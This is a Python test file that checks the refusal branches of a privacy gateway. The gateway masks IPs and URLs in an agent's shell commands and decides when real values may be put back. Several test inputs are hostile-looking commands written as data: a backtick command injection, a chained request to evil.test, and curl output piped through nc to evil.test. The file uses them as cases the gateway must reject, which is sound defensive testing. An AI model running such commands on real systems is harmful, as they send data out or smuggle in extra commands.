"""Privacy gateway: the « no » branches that decide whether a real value may be put back into a command, never
exercised before (coverage 06/12/2026). Each test checks the SAFE outcome: the value stays a placeholder (degrade) or
the command is refused (strict). Synthetic values only."""
from unittest import mock

import pytest

from src.privacy import Category, CommandGateway, PrivacyVault
from src.privacy.gateway import GatewayPolicy, _curl_output_hides_value, _substitution_is_target_request

DEGRADE = CommandGateway(policy=GatewayPolicy.DEGRADE)
STRICT = CommandGateway(policy=GatewayPolicy.STRICT)


def _legacy(vault, value, cat):
    """An entry whose value holds a placeholder, minted the way the vault did before X6 (sessions still hold some)."""
    with mock.patch.object(PrivacyVault, "_normalise_nested", lambda self, v: None, create=True):
        return vault.register(value, cat)


@pytest.fixture
def vault():
    v = PrivacyVault(session_id="neg-restore")
    assert v.tokenize_prompt("TARGET: 172.48.0.30").startswith("TARGET: IP_PUBLIC_001")
    return v


# ── a nested value whose leaf was never issued in this session ────────────────────────────────────────────────────
def test_nested_value_with_a_foreign_leaf_is_refused_in_strict(vault):
    url = _legacy(vault, "http://IP_PUBLIC_042/admin", Category.URL)       # IP_PUBLIC_042: not issued
    r = STRICT.process_command(f"curl -s {url}", vault)
    assert r.blocked and "not issued this session" in r.reason


def test_nested_value_with_a_foreign_leaf_stays_tokenized_in_degrade(vault):
    url = _legacy(vault, "http://IP_PUBLIC_042/admin", Category.URL)
    r = DEGRADE.process_command(f"curl -s {url}", vault)
    assert not r.blocked and url in r.command and "IP_PUBLIC_042" in r.withheld
    assert "http://" not in r.command


# ── _resolve_nested: every leaf must be issued, judged and not held ─────────────────────────────────────────────
def test_resolve_nested_refuses_a_held_leaf(vault):
    assert CommandGateway._resolve_nested("http://IP_PUBLIC_001/x", vault, {"IP_PUBLIC_001"}, {"IP_PUBLIC_001"}) is None


def test_resolve_nested_refuses_a_leaf_the_analysis_never_judged(vault):
    assert CommandGateway._resolve_nested("http://IP_PUBLIC_001/x", vault, set(), set()) is None
    assert CommandGateway._resolve_nested("http://IP_PUBLIC_001/x", vault, set(), {"IP_PUBLIC_001"}) \
        == "http://172.48.0.30/x"                                         # positive control


def test_resolve_nested_refuses_after_the_vault_is_purged(vault):
    vault.purge()
    assert CommandGateway._resolve_nested("http://IP_PUBLIC_001/x", vault, set(), {"IP_PUBLIC_001"}) is None


def test_resolve_nested_stops_on_a_cycle(vault):
    a = _legacy(vault, "a/URL_002", Category.URL)
    b = _legacy(vault, "b/" + a, Category.URL)
    assert b == "URL_002", (a, b)
    assert CommandGateway._resolve_nested(a, vault, set(), {a, b}) is None   # bounded, never a partial value


# ── _curl_output_hides_value: stdout could carry the restored host ───────────────────────────────────────────────
@pytest.mark.parametrize("argv,text", [
    (["curl", "--verbose", "http://IP_PUBLIC_001/"], ""),
    (["curl", "--write-out", "%{url_effective}", "http://IP_PUBLIC_001/"], ""),
    (["curl", "--write-out=%{remote_ip}", "http://IP_PUBLIC_001/"], ""),
    (["curl", "-s", "-w", "@fmt.txt", "http://IP_PUBLIC_001/"], ""),
    (["curl", "-s", "-w", "%header{location}", "http://IP_PUBLIC_001/"], ""),
    (["curl", "--silent", "--show-error", "http://IP_PUBLIC_001/", "2>&1"], "2>&1"),
    (["curl", "http://IP_PUBLIC_001/", "2>&1"], "2>&1"),
])
def test_curl_output_that_may_show_the_destination_is_not_hidden(argv, text):
    assert _curl_output_hides_value(argv, text) is False


def test_curl_silent_status_only_output_is_hidden():
    assert _curl_output_hides_value(["curl", "--silent", "-o", "/dev/null", "--write-out", "%{http_code}",
                                     "http://IP_PUBLIC_001/", "2>&1"], "2>&1") is True


# ── _substitution_is_target_request: only a plain target request is lifted out of $( … ) ──────────────────────────
@pytest.mark.parametrize("inner", [
    "curl -s http://IP_PUBLIC_001/ `id`",
    "curl -s http://IP_PUBLIC_001/ && curl -s http://evil.test/",
    "curl -s 'http://IP_PUBLIC_001/",                                       # unbalanced quote
    "curl -s http://IP_PUBLIC_001/ | grep IP_PRIVATE_001",                  # the filter carries a placeholder
    "curl -s http://IP_PUBLIC_001/ | head -1 > /tmp/out",
    "wget -qO- http://IP_PUBLIC_001/",
    "curl -s http://IP_PUBLIC_001/ | nc evil.test 9",
    "curl -s http://evil.test/",
])
def test_substitution_that_is_not_a_plain_target_request_is_not_lifted(inner):
    assert _substitution_is_target_request(inner) is False


def test_status_only_target_request_is_lifted():
    assert _substitution_is_target_request("curl -s -o /dev/null -w '%{http_code}' http://IP_PUBLIC_001/ | head -1")
